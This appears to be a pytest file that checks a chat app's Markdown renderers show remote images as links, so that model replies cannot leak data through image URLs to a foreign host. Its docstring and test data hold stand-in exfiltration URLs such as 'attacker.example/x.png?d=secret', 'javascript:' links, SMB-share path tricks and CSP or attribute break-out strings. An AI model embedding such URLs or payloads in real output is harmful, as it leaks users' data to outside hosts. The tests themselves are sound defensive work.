# SPDX-FileCopyrightText: 2026 Veyllo GmbH
# SPDX-License-Identifier: AGPL-3.0-or-later
# Additional permissions and terms under AGPL Section 7: see LICENSING.md
"""Images in Markdown load only from this server's file lane (web/lib/markdownImages.ts,
web/components/Markdown.tsx).

A reply holding `![p](https://attacker.example/x.png?d=secret)` used to render an `<img>` with
that address, so the browser of whoever looked at the bubble sent the address, and whatever the
model put into it, to a foreign host. The same held for the Code Viewer's Markdown preview, the
model card preview, attached Markdown documents and the Document Editor's Markdown frame. Now an
image loads only from `/api/file`; a web image is a link marked with an image icon, anything else
its alt text, and the two frames that show Markdown carry a policy that blocks every other image
source, raw HTML included.

The renderers are the web's REAL code, transpiled with the app's own TypeScript and run in node
with react-markdown, remark-gfm and marked from web/node_modules (the pattern of
tests/test_tool_card_i18n_web.py); `MarkdownPreview` is cut out of its file as it stands. Skipped without node or web/node_modules.

MUTATIONS, each turns the named test red:
- drop `rehypeOwnImagesOnly` from the wrapper's `rehypePlugins`
  -> test_a_remote_image_in_a_bubble_is_a_link_not_an_image, test_an_image_without_alt_is_labelled_with_its_address,
     test_the_preview_and_the_model_card_follow_the_same_rule;
- drop the `insideLink` branch in `rewriteImages` (an image in a link then becomes a nested link)
  -> test_an_image_inside_a_link_is_the_links_text;
- make `ownImageSrc` skip the `normalizeDownloadHref` candidate
  -> test_own_images_load_from_the_file_lane, test_the_decision_over_hostile_and_own_sources;
- compare the origin only (drop `url.pathname === OWN_FILE_LANE`)
  -> test_the_decision_over_hostile_and_own_sources;
- drop the `walkTokens` hook of the document renderer
  -> test_an_attached_markdown_document_shows_remote_images_as_links;
- `marked.use(...)` on the shared instance instead of `new Marked(...)`
  -> test_an_attached_markdown_document_shows_remote_images_as_links (the editor's output changes);
- remove `${markdownFrameHead()}` from one DocumentViewer builder, or `${framePolicy}` from the
  editor's frame write -> test_both_markdown_frames_carry_the_policy_first;
- `img-src 'self'` or a trailing slash on the lane in `markdownFramePolicy`
  -> test_the_frame_policy_allows_only_the_file_lane;
- a CDN host or a second source back in the frame's `style-src`, or the sheet path dropped from it
  -> test_the_frame_policy_allows_only_the_file_lane, test_the_frame_sheet_link_and_policy_name_the_same_path;
- drop the `SHEET_SHAPE` or the origin check of the sheet, or the sheet's `href` without its origin
  -> test_the_frame_sheet_link_and_policy_name_the_same_path;
- a sheet after the inline `<style>`, or a literal `<link` in a frame head
  -> test_both_markdown_frames_carry_the_policy_first;
- another github-markdown-css file in `markdownStylesheets.ts`, a second module naming the package,
  a range instead of the exact `5.2.0`, another lock integrity or a missing licence entry
  -> test_the_markdown_sheets_come_from_the_lock;
- `import ReactMarkdown from 'react-markdown'` back in CodeViewer.tsx, or `import('marked')` back
  in DocumentEditor.tsx -> test_one_importer_per_markdown_library;
- the editor calling `renderMarkdownDocument` -> test_the_editor_keeps_the_files_markup;
- a local `normalizeDownloadHref` back in page.tsx, `normalizeDownloadHref(href)` back in the
  chat's anchor, or `renderMarkdownLinks` back -> test_the_chat_uses_the_wrapper_and_the_moved_link_rule;
- remove `urlTransform={urlTransform}` from the wrapper's `<ReactMarkdown>` (react-markdown's
  default then empties `sandbox:` and `C:` links)
  -> test_a_file_link_goes_to_the_file_lane, test_the_chat_uses_the_wrapper_and_the_moved_link_rule;
- the sandbox path relative again (`toFileLane(path)`, the server resolves it against its own
  working directory) -> test_a_file_link_goes_to_the_file_lane, test_own_images_load_from_the_file_lane,
  test_the_decision_over_hostile_and_own_sources, test_the_chat_uses_the_wrapper_and_the_moved_link_rule;
- strip one leading slash only (`sandbox://host/s` keeps a share spelling)
  -> test_the_chat_uses_the_wrapper_and_the_moved_link_rule;
- the transform without `defaultUrlTransform`, or `urlTransform = (url) => url`
  -> test_dangerous_link_schemes_stay_empty;
- the sandbox prefix case-insensitive, or `sandbox:` without its slash
  -> test_dangerous_link_schemes_stay_empty;
- the transform failing closed on everything but the file lane
  -> test_safe_links_are_unchanged;
- drop the early return for an address already on the file lane
  -> test_an_own_file_link_is_not_wrapped_twice;
- normalize `img[src]` in the transform as well, without that early return
  -> test_own_images_load_from_the_file_lane, test_a_windows_or_encoded_picture_path_loads_from_the_file_lane;
- drop the percent-decoding (`spelledPath` returning its input; Markdown hands over `C:%5C...`)
  -> test_a_file_link_goes_to_the_file_lane, test_a_windows_or_encoded_picture_path_loads_from_the_file_lane;
- map a protocol-relative `//host/x` to the file lane -> test_safe_links_are_unchanged;
- decode twice (`decodeURIComponent(decodeURIComponent(value))`)
  -> test_the_chat_uses_the_wrapper_and_the_moved_link_rule;
- encode the fragment into the path (split nothing at `#`), or drop the fragment
  -> test_a_file_link_goes_to_the_file_lane, test_the_chat_uses_the_wrapper_and_the_moved_link_rule;
- split at the last `#` (`lastIndexOf`) -> test_the_chat_uses_the_wrapper_and_the_moved_link_rule;
- split after decoding (a `%23` in the name then cuts it) -> test_the_chat_uses_the_wrapper_and_the_moved_link_rule,
  test_a_file_link_goes_to_the_file_lane, test_the_decision_over_hostile_and_own_sources;
- render a picture link without its icon (`if (true) return <Anchor ...>` in the wrapper)
  -> test_a_remote_image_in_a_bubble_is_a_link_not_an_image;
- try the http base first (`//host/x` then reads as http)
  -> test_a_remote_image_in_a_bubble_is_a_link_not_an_image.

The frame policy itself was measured once in headless Chromium (the frames' sandbox flags, a
policy built by `markdownFramePolicy`): remote `img`, `srcset`, `video poster`, `iframe`, CSS
`url()`, `/api/file/x` and any other path of the server fetched nothing, `/api/file?path=...`
loaded. The suite has no browser, so these tests pin the policy's text and its place.
"""
import json
import re
import shutil
import subprocess
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
WEB = ROOT / "web"
LIB = WEB / "lib" / "markdownImages.ts"
WRAPPER = WEB / "components" / "Markdown.tsx"
PAGE = WEB / "app" / "page.tsx"
CHAT_MARKDOWN = WEB / "components" / "chat" / "ChatMarkdown.tsx"
CODE_VIEWER = WEB / "components" / "CodeViewer.tsx"
SETTINGS = WEB / "components" / "SettingsModal.tsx"
DOC_VIEWER = WEB / "components" / "DocumentViewer.tsx"
DOC_EDITOR = WEB / "components" / "DocumentEditor.tsx"
SANITIZE = WEB / "lib" / "sanitize.ts"
LOCALES = ("en", "de", "ja", "ko", "th", "tr", "zh")


def _source(path):
    # hostile_env checks the tree out with CRLF line ends.
    return path.read_bytes().decode("utf-8").replace("\r\n", "\n")


def _slice(path, start, end):
    text = _source(path)
    i = text.index(start)
    return text[i:text.index(end, i)]


_SCRIPT = r"""
const path = require('path'), fs = require('fs');
const W = process.argv[1];
const req = require('module').createRequire(path.join(W, 'package.json'));
const ts = req('typescript'), React = req('react');
const { renderToStaticMarkup } = req('react-dom/server');
const [files, ops] = JSON.parse(fs.readFileSync(0, 'utf8'));
function load(src, stubs) {
  const js = ts.transpileModule(src, {compilerOptions: {module: ts.ModuleKind.CommonJS,
    jsx: ts.JsxEmit.React, target: ts.ScriptTarget.ES2019, esModuleInterop: true}}).outputText;
  const m = {exports: {}};
  new Function('require', 'module', 'exports', js)((id) => (id in stubs ? stubs[id] : req(id)), m, m.exports);
  return m.exports;
}
const catalogue = (locale) => JSON.parse(fs.readFileSync(path.join(W, 'messages', locale + '.json'), 'utf8'));
let messages = catalogue('en');
const stubs = {
  '@/lib/utils': {cn: (...a) => a.filter(Boolean).join(' '), getApiBase: () => ''},
  'lucide-react': new Proxy({}, {get: (_, name) => (name === '__esModule' ? undefined
    : (props) => React.createElement('svg', {'data-icon': String(name), 'aria-hidden': props['aria-hidden']}))}),
  // next-intl's useTranslations, reading the real catalogue of the current locale.
  'next-intl': {useTranslations: (ns) => (key) => {
    const value = (messages[ns] || {})[key];
    if (typeof value !== 'string') throw new Error('missing message ' + ns + '.' + key);
    return value;
  }},
  // sanitize.ts only needs DOMPurify for its DOM half; the decision it exports is pure.
  'dompurify': {__esModule: true, default: {isSupported: false}},
};
// The build path of the sheet (new URL(..., import.meta.url) has no CommonJS form).
stubs['@/lib/markdownStylesheets'] = files.sheets;
stubs['@/lib/markdownImages'] = load(files.lib, stubs);
stubs['@/components/Markdown'] = load(files.wrapper, stubs);
let lib = stubs['@/lib/markdownImages'];
const sanitize = load(files.sanitize, stubs);
const viewer = load(files.viewer, stubs);
const { Markdown } = stubs['@/components/Markdown'];
const chat = load(files.chat, stubs);
const preview = load(files.preview, stubs);
(async () => {
  const out = [];
  for (const [op, arg, extra] of ops) {
    if (op === 'locale') { messages = catalogue(arg); out.push(arg); }
    else if (op === 'markdown') out.push(renderToStaticMarkup(React.createElement(Markdown, null, arg)));
    else if (op === 'chat') out.push(renderToStaticMarkup(React.createElement(chat.ChatMarkdown, {dark: !!extra}, arg)));
    else if (op === 'preview') out.push(renderToStaticMarkup(React.createElement(preview.MarkdownPreview, {source: arg})));
    else if (op === 'own') out.push(lib.ownImageSrc(arg));
    else if (op === 'link') out.push(lib.imageLinkHref(arg));
    else if (op === 'normalize') out.push(lib.normalizeDownloadHref(arg));
    else if (op === 'doc') out.push(lib.renderMarkdownDocument(arg));
    else if (op === 'editor') out.push(await lib.renderMarkdownForEditor(arg));
    else if (op === 'global') out.push(req('marked').marked.parse(arg, {gfm: true, breaks: false}));
    else if (op === 'policy') out.push(lib.markdownFramePolicy(arg));
    else if (op === 'sheet') out.push(lib.markdownSheetLink(arg));
    else if (op === 'sheets') { stubs['@/lib/markdownStylesheets'] = arg; lib = load(files.lib, stubs); out.push(null); }
    else if (op === 'strip') out.push(lib.stripRawEmbeds(arg));
    else if (op === 'keep') out.push(sanitize.ownSourceValue(arg[0], arg[1], arg[2]));
    else if (op === 'isHtml') out.push(viewer.isHtmlDocument(arg));
    else throw new Error('unknown op ' + op);
  }
  process.stdout.write(JSON.stringify(out));
})().catch((e) => { console.error(e); process.exit(1); });
"""


def _run(ops):
    if shutil.which("node") is None:
        pytest.skip("node is not installed")
    for pkg in ("react-markdown", "remark-gfm", "marked", "typescript", "react-dom"):
        if not (WEB / "node_modules" / pkg).is_dir():
            pytest.skip(f"web/node_modules/{pkg} is not installed")
    chat = "import React from 'react';\n" + _source(CHAT_MARKDOWN)
    preview = ("import React from 'react';\n"
               "import { Markdown } from '@/components/Markdown';\n"
               + _slice(CODE_VIEWER, "function MarkdownPreview", "// ── Language detection")
               + "\nexport { MarkdownPreview };\n")
    # The viewer's document-kind helpers, cut out as they stand (the component itself pulls in
    # PDF and Word renderers).
    viewer = "\n".join(_slice(DOC_VIEWER, f"function {name}(", "\n}\n") + "\n}\n" for name in
                       ("extractHtmlContent", "isHtmlDocument", "isMarkdownDocument"))
    viewer = ("type DocumentViewerDocument = { name?: string; content?: string };\n" + viewer
              + "export { isHtmlDocument };\n")
    files = {"lib": _source(LIB), "wrapper": _source(WRAPPER), "chat": chat, "preview": preview,
             "sanitize": _source(SANITIZE), "viewer": viewer, "sheets": SHEETS}
    out = subprocess.run(["node", "-e", _SCRIPT, str(WEB)], input=json.dumps([files, ops]),
                         capture_output=True, text=True, encoding="utf-8")
    assert out.returncode == 0, out.stderr
    return json.loads(out.stdout)


def _anchors(html):
    return re.findall(r"<a\b[^>]*>", html)


PICTURE_LINK_EN = "Picture on another server. Opens in a new tab."


def _visible(html):
    """The text a sighted reader sees: without the screen-reader-only note and the tags."""
    html = re.sub(r'<span class="sr-only">.*?</span>', "", html)
    return re.sub(r"<[^>]+>", "", html).strip()


# A synthetic build path for the github-markdown-css light sheet, the shape the bundler emits.
LIGHT = "/_next/static/media/github-markdown-light.0abc.css"
SHEETS = {"MARKDOWN_SHEET_LIGHT": LIGHT}

SECRET = "https://attacker.example/x.png?d=secret"
REMOTE_FORMS = [
    ("inline", f"![p]({SECRET})", SECRET),
    ("reference", "![p][r]\n\n[r]: https://ref.example/z.png", "https://ref.example/z.png"),
    ("protocol-relative", "![p](//proto.example/rel.png)", "https://proto.example/rel.png"),
    ("scheme-relative", "![p](https:host.example/x.png)", "https://host.example/x.png"),
    ("own server by host", "![p](http://localhost:3000/api/file?path=a)", "http://localhost:3000/api/file?path=a"),
]


@pytest.mark.parametrize("dark", [False, True], ids=["bot", "user"])
def test_a_remote_image_in_a_bubble_is_a_link_not_an_image(dark):
    outs = _run([["chat", md, dark] for _, md, _ in REMOTE_FORMS])
    for (form, _, url), html in zip(REMOTE_FORMS, outs):
        assert "<img" not in html, f"{form}: the bubble still loads the image: {html}"
        anchors = _anchors(html)
        assert len(anchors) == 1, f"{form}: {html}"
        href = url.replace("&", "&amp;")
        assert f'href="{href}"' in anchors[0], f"{form}: {html}"
        assert 'target="_blank"' in anchors[0] and 'rel="noopener noreferrer"' in anchors[0], html
        title = re.search(r'<span title="([^"]*)"', html)
        assert title and title.group(1).split("\n") == [PICTURE_LINK_EN, href], f"{form}: hover text: {html}"
        assert 'data-icon="Image"' in html, f"{form}: no image icon: {html}"
        assert _visible(html) == "p", f"{form}: label is not the alt text: {html}"
        assert f'<span class="sr-only"> {PICTURE_LINK_EN}</span>' in html, f"{form}: nothing for a screen reader"


def test_an_image_without_alt_is_labelled_with_its_address():
    [html] = _run([["chat", "![](https://a.example/y.png)", False]])
    assert "<img" not in html
    assert _visible(html) == "https://a.example/y.png"


def test_an_image_inside_a_link_is_the_links_text():
    [html, own] = _run([
        ["chat", "[![b](https://badge.example/b.svg)](https://x.example)", False],
        ["chat", "[![b](/api/file?path=b.png)](https://x.example)", False],
    ])
    assert "<img" not in html, html
    anchors = _anchors(html)
    assert len(anchors) == 1 and 'href="https://x.example"' in anchors[0], html
    assert re.sub(r"<[^>]+>", "", html).strip() == "b", html
    # An own picture inside a link stays a picture.
    assert '<img src="/api/file?path=b.png"' in own or 'src="/api/file?path=b.png"' in own, own


OWN_FORMS = [
    ("![c](/api/file?path=out%2Fc.png)", "/api/file?path=out%2Fc.png"),
    ("![c](sandbox:/out/c.png)", "/api/file?path=%2Fout%2Fc.png"),
    ("![c](/home/user/c.png)", "/api/file?path=%2Fhome%2Fuser%2Fc.png"),
]


def test_own_images_load_from_the_file_lane():
    outs = _run([["chat", md, False] for md, _ in OWN_FORMS])
    for (md, src), html in zip(OWN_FORMS, outs):
        imgs = re.findall(r"<img\b[^>]*>", html)
        assert len(imgs) == 1, f"{md}: {html}"
        assert f'src="{src}"' in imgs[0], f"{md}: {html}"
        assert 'class="max-w-full h-auto rounded my-2"' in imgs[0] and 'alt="c"' in imgs[0], html
        assert "<a" not in html, html


HOSTILE = [
    "/api/config", "/api/files", "https://attacker.example/x.png", "//host.example/x",
    "/\\host.example/x", "https:host.example/x", "http://localhost:3000/api/file?path=a",
    "data:image/png;base64,AAAA", "blob:http://localhost:3000/abc", "javascript:alert(1)",
    "", "   ", "relative/pic.png", "ftp://host.example/x.png",
]


def test_the_decision_over_hostile_and_own_sources():
    srcs = HOSTILE + ["/api/file/../config", "/api/file?path=a.png#frag", "api/file?path=a", "C:\\Users\\a\\c.png",
                      "sandbox:/a b.png", "/home/user/c.png", "/home/user/C%23.png#x", "/home/user/C#.png"]
    outs = _run([["own", s] for s in srcs])
    got = dict(zip(srcs, outs))
    for s in HOSTILE:
        if s.startswith("/") and not s.startswith(("//", "/\\")):
            # A host path is a file the links already send to the file lane; never the path itself.
            assert got[s] == "/api/file?path=" + _quote(s), (s, got[s])
        else:
            assert got[s] is None, (s, got[s])
    assert got["/api/file/../config"] == "/api/file?path=%2Fapi%2Ffile%2F..%2Fconfig"
    assert got["/api/file?path=a.png#frag"] == "/api/file?path=a.png"
    # Relative to any page of the UI this is the file lane itself; it is returned absolute.
    assert got["api/file?path=a"] == "/api/file?path=a"
    assert got["C:\\Users\\a\\c.png"] == "/api/file?path=C%3A%5CUsers%5Ca%5Cc.png"
    assert got["sandbox:/a b.png"] == "/api/file?path=%2Fa%20b.png"
    assert got["/home/user/c.png"] == "/api/file?path=%2Fhome%2Fuser%2Fc.png"
    # A picture keeps path and query only: `%23` is a `#` in the name, a bare `#` starts a fragment.
    assert got["/home/user/C%23.png#x"] == "/api/file?path=%2Fhome%2Fuser%2FC%23.png"
    assert got["/home/user/C#.png"] == "/api/file?path=%2Fhome%2Fuser%2FC"
    for s, value in got.items():
        assert value is None or value.startswith("/api/file?"), (s, value)


def _quote(s):
    from urllib.parse import quote
    return quote(s, safe="~()*!.'")


def test_the_preview_and_the_model_card_follow_the_same_rule():
    md = f"![p]({SECRET})\n\n![c](sandbox:/out/c.png)\n\n[docs](https://docs.example)"
    preview, card = _run([["preview", md], ["markdown", md]])
    for name, html in (("code viewer preview", preview), ("model card", card)):
        imgs = re.findall(r"<img\b[^>]*>", html)
        assert len(imgs) == 1 and 'src="/api/file?path=%2Fout%2Fc.png"' in imgs[0], f"{name}: {html}"
        assert SECRET.replace("&", "&amp;") in html and 'data-icon="Image"' in html, f"{name}: {html}"
        for a in _anchors(html):
            assert 'target="_blank"' in a and 'rel="noopener noreferrer"' in a, f"{name}: {a}"
    # The preview keeps its own picture style.
    assert 'class="max-w-full rounded my-3"' in preview, preview
    assert "<Markdown>{modelPreviewData.card_content}</Markdown>" in _source(SETTINGS)


def test_an_attached_markdown_document_shows_remote_images_as_links():
    md = (f"![p]({SECRET})\n\n![c](/api/file?path=c.png)\n\n"
          "[![b](https://badge.example/b.svg)](https://x.example)\n\n![](https://a.example/y.png)\n\n"
          "![d](data:image/png;base64,AAAA)")
    doc, editor, glob = _run([["doc", md], ["editor", md], ["global", md]])
    imgs = re.findall(r"<img\b[^>]*>", doc)
    assert imgs == ['<img src="/api/file?path=c.png" alt="c">'], doc
    secret = SECRET.replace("&", "&amp;")
    link = re.search(r'<a href="([^"]*)" target="_blank" rel="noopener noreferrer" title="([^"]*)"><span style="white-space:nowrap">(<svg\b.*?</svg>)p</span></a>', doc)
    assert link and link.group(1) == link.group(2) == secret, doc
    # The picture cue of the UI, drawn inline: the frame loads nothing.
    assert 'aria-hidden="true"' in link.group(3) and "http://www.w3.org/2000/svg" in link.group(3)
    assert re.search(r"<svg\b", link.group(3)) and "href=" not in link.group(3) and "url(" not in link.group(3)
    assert '<a href="https://x.example">b</a>' in doc, doc
    assert "</svg>h</span>ttps://a.example/y.png</a>" in doc, doc
    assert "data:" not in doc, doc
    # The editor keeps every picture as written (its markup is saved), and the shared instance is
    # untouched by the document renderer.
    assert editor == glob
    assert f'<img src="{SECRET.replace("&", "&amp;")}" alt="p">' in editor, editor
    assert '<img src="https://badge.example/b.svg" alt="b">' in editor, editor


def test_the_frame_policy_allows_only_the_file_lane():
    good, empty, hostile = _run([["policy", "http://localhost:3000"], ["policy", ""],
                                 ["policy", 'http://x" onload="y']])
    assert good.startswith('<meta http-equiv="Content-Security-Policy" content="')
    content = good.split('content="', 1)[1].rsplit('"', 1)[0]
    directives = dict(d.strip().split(" ", 1) for d in content.split(";"))
    assert directives["default-src"] == "'none'"
    assert directives["img-src"] == "http://localhost:3000/api/file data: blob:"
    assert directives["media-src"] == "http://localhost:3000/api/file data: blob:"
    assert "'self'" not in content and "*" not in content
    # Styles: inline, and the one sheet of the web build by exact path, no host at all.
    assert directives["style-src"] == f"'unsafe-inline' http://localhost:3000{LIGHT}"
    assert "cdnjs" not in good
    for policy in (empty, hostile):
        inner = policy.split('content="', 1)[1].rsplit('"', 1)[0]
        assert "img-src data: blob:" in inner and "onload" not in policy, policy
        inner_directives = dict(d.strip().split(" ", 1) for d in inner.split(";"))
        assert inner_directives["style-src"] == "'unsafe-inline'", policy


def _style_src(policy):
    content = policy.split('content="', 1)[1].rsplit('"', 1)[0]
    return dict(d.strip().split(" ", 1) for d in content.split(";"))["style-src"]


# Build paths the shape check must refuse: the prerender's file path, a URL, an attribute or
# policy break-out, a climb out of /_next/static, another file type.
HOSTILE_SHEETS = (
    "file:///home/user/web/node_modules/github-markdown-css/github-markdown-light.css",
    "/home/user/web/node_modules/github-markdown-css/github-markdown-light.css",
    "https://cdnjs.cloudflare.com/ajax/libs/github-markdown-css/5.2.0/github-markdown-light.min.css",
    '/_next/static/media/a".css',
    "/_next/static/media/a.css onerror=x",
    "/_next/static/../../api/file.css",
    "/_next/static/media/a.css;script-src *",
    "/_next/static/media/a.js",
)


def test_the_frame_sheet_link_and_policy_name_the_same_path():
    origin = "http://localhost:3000"
    good, empty, hostile = _run([
        ["sheet", origin], ["sheet", ""], ["sheet", 'http://x" onload="y']])
    assert good == f'<link rel="stylesheet" href="{origin}{LIGHT}"/>'
    assert empty == hostile == ""

    ops = []
    for path in HOSTILE_SHEETS:
        ops += [["sheets", {"MARKDOWN_SHEET_LIGHT": path}], ["policy", origin], ["sheet", origin]]
    out = _run(ops)
    for i, path in enumerate(HOSTILE_SHEETS):
        _, policy, link = out[3 * i:3 * i + 3]
        assert _style_src(policy) == "'unsafe-inline'", (path, policy)
        assert path not in policy, (path, policy)
        assert link == "", path


SHEET_MODULE = WEB / "lib" / "markdownStylesheets.ts"


def test_the_markdown_sheets_come_from_the_lock():
    module = _source(SHEET_MODULE)
    loads = re.findall(r"^export const (\w+) = new URL\('([^']+)', import\.meta\.url\)\.pathname;$",
                       module, re.M)
    assert loads == [("MARKDOWN_SHEET_LIGHT", "github-markdown-css/github-markdown-light.css")], loads
    assert module.count("new URL(") == 1

    namers = []
    for folder in ("app", "components", "lib", "hooks"):
        for path in sorted((WEB / folder).rglob("*")):
            if path.suffix in (".ts", ".tsx", ".js", ".mjs", ".css") and path not in (
                    SHEET_MODULE, WEB / "lib" / "licenses_data.ts"):
                # The package as a module specifier (an import, a require, a URL, a CSS @import).
                if re.search(r"""['"`]github-markdown-css(?:/|['"`])""", _source(path)):
                    namers.append(path.relative_to(ROOT).as_posix())
    assert namers == [], f"only web/lib/markdownStylesheets.ts may name the package: {namers}"
    assert ("{ name: 'github-markdown-css', license: 'MIT', "
            "url: 'https://github.com/sindresorhus/github-markdown-css' }") in _source(WEB / "lib" / "licenses_data.ts")

    # Exact: the package is pure style, any other version is a visible change.
    manifest = json.loads(_source(WEB / "package.json"))
    assert manifest["dependencies"]["github-markdown-css"] == "5.2.0"
    entry = json.loads(_source(WEB / "package-lock.json"))["packages"]["node_modules/github-markdown-css"]
    assert entry["version"] == "5.2.0"
    assert entry["integrity"] == ("sha512-hq5RaCInSUZ48bImOZpkppW2/MT44StRgsbsZ8YA4vJFwLKB/"
                                  "Vo3k7R2t+pUGqO+ThG0QDMi96TewV/B3vyItg==")

    installed = WEB / "node_modules" / "github-markdown-css"
    if not (installed / "package.json").is_file():
        pytest.skip("web/node_modules is not installed; the lock and the specifiers are checked statically")
    assert json.loads(_source(installed / "package.json"))["version"] == "5.2.0"
    for _, spec in loads:
        assert installed.joinpath(*spec.split("/")[1:]).is_file(), spec


def test_both_markdown_frames_carry_the_policy_first():
    viewer = _source(DOC_VIEWER)
    heads = re.findall(r"\(mdHtml \? `<!DOCTYPE html><html[^>]*><head>([^`]*?)</head><body>\$\{mdHtml\}", viewer)
    assert len(heads) == 1, "expected the dock's Markdown document"
    head = heads[0]
    assert head.startswith("${markdownFrameHead()}"), head
    helper = _slice(DOC_VIEWER, "function markdownFrameHead()", "\n}\n")
    assert "markdownFramePolicy(" in helper and "window.location.origin" in helper
    # The light sheet after the policy and before the inline overrides, which must win the
    # cascade. No literal sheet address.
    call = "${markdownFrameSheet()}"
    assert head.count("markdownFrameSheet(") == 1 and head.count(call) == 1, head
    assert head.index("${markdownFrameHead()}") < head.index(call) < head.index("<style>"), head
    assert "<link" not in head, head
    sheet_helper = _slice(DOC_VIEWER, "function markdownFrameSheet(", "\n}\n")
    assert "markdownSheetLink(" in sheet_helper and "window.location.origin" in sheet_helper
    assert viewer.count("renderMarkdownDocument(doc.content)") == 1

    editor = _source(DOC_EDITOR)
    write = re.search(r"doc\.write\(\s*`<!DOCTYPE html><html><head>([^`]*)</head><body></body></html>`", editor)
    assert write and write.group(1).startswith("${framePolicy}"), "the editor frame's head lost the policy"
    assert ("const framePolicy = isMarkdownPath(filePath) ? markdownFramePolicy(window.location.origin) : '';"
            in editor)


_IMPORT = re.compile(r"""(?:from\s+|import\s*\(\s*|require\s*\(\s*|import\s+)['"]({names})['"]""")


def test_one_importer_per_markdown_library():
    allowed = {"react-markdown": WRAPPER, "remark-gfm": WRAPPER, "marked": LIB}
    pattern = re.compile(_IMPORT.pattern.format(names="|".join(re.escape(n) for n in allowed)))
    found = {name: [] for name in allowed}
    for folder in ("app", "components", "lib", "hooks"):
        for path in sorted((WEB / folder).rglob("*")):
            if path.suffix not in (".ts", ".tsx") or path.name == "licenses_data.ts":
                continue
            for name in pattern.findall(_source(path)):
                found[name].append(path)
    for name, paths in found.items():
        where = [p.relative_to(ROOT).as_posix() for p in paths]
        assert paths == [allowed[name]], f"{name} is imported by {where}, allowed only in {allowed[name].relative_to(ROOT).as_posix()}"


def test_the_editor_keeps_the_files_markup():
    branch = _slice(DOC_EDITOR, "if (isMarkdownPath(filePath)) {\n                // Render Markdown", "savedContentRef.current = text;")
    assert "text = await renderMarkdownForEditor(text);" in branch
    assert "renderMarkdownDocument" not in _source(DOC_EDITOR)


NORMALIZE_CASES = [
    ("sandbox:/a b", "/api/file?path=%2Fa%20b"),
    ("sandbox:///x", "/api/file?path=%2Fx"),
    # Never spelled as a share: `//host/s` is SMB to that host on a Windows server.
    ("sandbox://evil.example/s/x", "/api/file?path=%2Fevil.example%2Fs%2Fx"),
    ("sandbox:/%5C%5Cevil.example%5Cs%5Cx", "/api/file?path=%2Fevil.example%5Cs%5Cx"),
    ("sandbox:/C:/Users/a/x", "/api/file?path=C%3A%2FUsers%2Fa%2Fx"),
    ("/api/file?path=a", "/api/file?path=a"),
    ("/home/user/r.pdf", "/api/file?path=%2Fhome%2Fuser%2Fr.pdf"),
    ("C:\\x\\r.pdf", "/api/file?path=C%3A%5Cx%5Cr.pdf"),
    # As Markdown hands them over (percent-encoded): the path itself goes to the server.
    ("C:%5Cx%5Cr.pdf", "/api/file?path=C%3A%5Cx%5Cr.pdf"),
    ("/home/user/B%C3%BCcher/My%20File.csv", "/api/file?path=%2Fhome%2Fuser%2FB%C3%BCcher%2FMy%20File.csv"),
    ("/home/user/100%.csv", "/api/file?path=%2Fhome%2Fuser%2F100%25.csv"),
    # Decoded exactly once: an escaped escape reaches a file whose name holds `%20` literally.
    ("/home/user/a%2520b.csv", "/api/file?path=%2Fhome%2Fuser%2Fa%2520b.csv"),
    ("sandbox:/out/a%2520b.csv", "/api/file?path=%2Fout%2Fa%2520b.csv"),
    # The first `#` starts the fragment, which stays after the file lane's address; `%23` is a
    # `#` inside the file name.
    ("/home/user/report.pdf#page=2", "/api/file?path=%2Fhome%2Fuser%2Freport.pdf#page=2"),
    ("sandbox:/out/r.pdf#page=3", "/api/file?path=%2Fout%2Fr.pdf#page=3"),
    ("C:\\x\\r.pdf#page=4", "/api/file?path=C%3A%5Cx%5Cr.pdf#page=4"),
    ("/home/user/C%23.md#intro", "/api/file?path=%2Fhome%2Fuser%2FC%23.md#intro"),
    # Split at the FIRST `#`, and before decoding: the `%23` after an escape stays in the name.
    ("/home/user/a.pdf#x#y", "/api/file?path=%2Fhome%2Fuser%2Fa.pdf#x#y"),
    ("/home/user/B%C3%BCcher/C%23.md#i", "/api/file?path=%2Fhome%2Fuser%2FB%C3%BCcher%2FC%23.md#i"),
    ("/api/file?path=a#x", "/api/file?path=a#x"),
    ("//host.example/x#y", "//host.example/x#y"),
    ("https://x.example/r", "https://x.example/r"),
    # A browser reads these as another host: a web link, not a file.
    ("//host.example/x", "//host.example/x"),
    ("/%5Chost.example/x", "/%5Chost.example/x"),
    ("SANDBOX:/x", "SANDBOX:/x"),
    ("sandbox:javascript:alert(1)", "sandbox:javascript:alert(1)"),
    ("relative/a.csv", "relative/a.csv"),
]


def test_the_chat_uses_the_wrapper_and_the_moved_link_rule():
    page = _source(PAGE)
    chat = _source(CHAT_MARKDOWN)
    assert "import { ChatMarkdown } from '@/components/chat/ChatMarkdown';" in page and "<ReactMarkdown" not in page
    assert re.search(r"<Markdown\s+components=", chat) and "</Markdown>" in chat
    # The wrapper decides every link; the chat's anchor takes the href as it comes.
    assert "normalizeDownloadHref" not in page, "page.tsx maps links on its own again"
    assert "<a href={href} " in chat
    assert "renderMarkdownLinks" not in page
    wrapper = _source(WRAPPER)
    assert "urlTransform={urlTransform}" in wrapper and "defaultUrlTransform(" in wrapper
    out = _run([["normalize", raw] for raw, _ in NORMALIZE_CASES] + [["chat", "[r](/home/user/r.pdf)", False]])
    for (raw, want), got in zip(NORMALIZE_CASES, out):
        assert got == want, (raw, got)
    assert 'href="/api/file?path=%2Fhome%2Fuser%2Fr.pdf"' in out[-1] and "data-icon" not in out[-1], out[-1]


@pytest.mark.parametrize("dark", [False, True], ids=["bot", "user"])
def test_a_wide_block_stays_inside_its_bubble(dark):
    """A fence without a language kept its text on one line, and the bubble grew with it, across
    the panel beside the chat. MUTATIONS: drop the `pre` (or its `[&>code]` classes) or the `table` of ChatMarkdown.tsx; take
    `min-w-0` or `break-words` from a bubble - red."""
    text, code, table = _run([
        ["chat", "```\none long line\n```", dark], ["chat", "```python\nx = 1\n```", dark],
        ["chat", "| a |\n|---|\n| b |", dark]])
    for html, wraps in ((text, True), (code, False)):
        (box,) = re.findall(r'<pre class="([^"]*)"', html)
        assert html.count("<pre") == 1, html
        assert ("whitespace-pre-wrap" in box and "break-words" in box) is wraps, box
        assert ("overflow-x-auto" in box) is not wraps, box
        # The look of inline code, a padding of its own, would push the first line in.
        assert "[&amp;&gt;code]:bg-transparent [&amp;&gt;code]:p-0" in box, box
    assert re.search(r'<div class="overflow-x-auto"><table', table), table
    page = _source(PAGE)
    bubbles = [line for line in page.splitlines() if "leading-relaxed" in line and "shadow-sm" in line
               and "rounded-2xl" in line and re.search(r"px-[45] py-[23]", line)]
    assert len(bubbles) == 4, bubbles
    for line in bubbles:
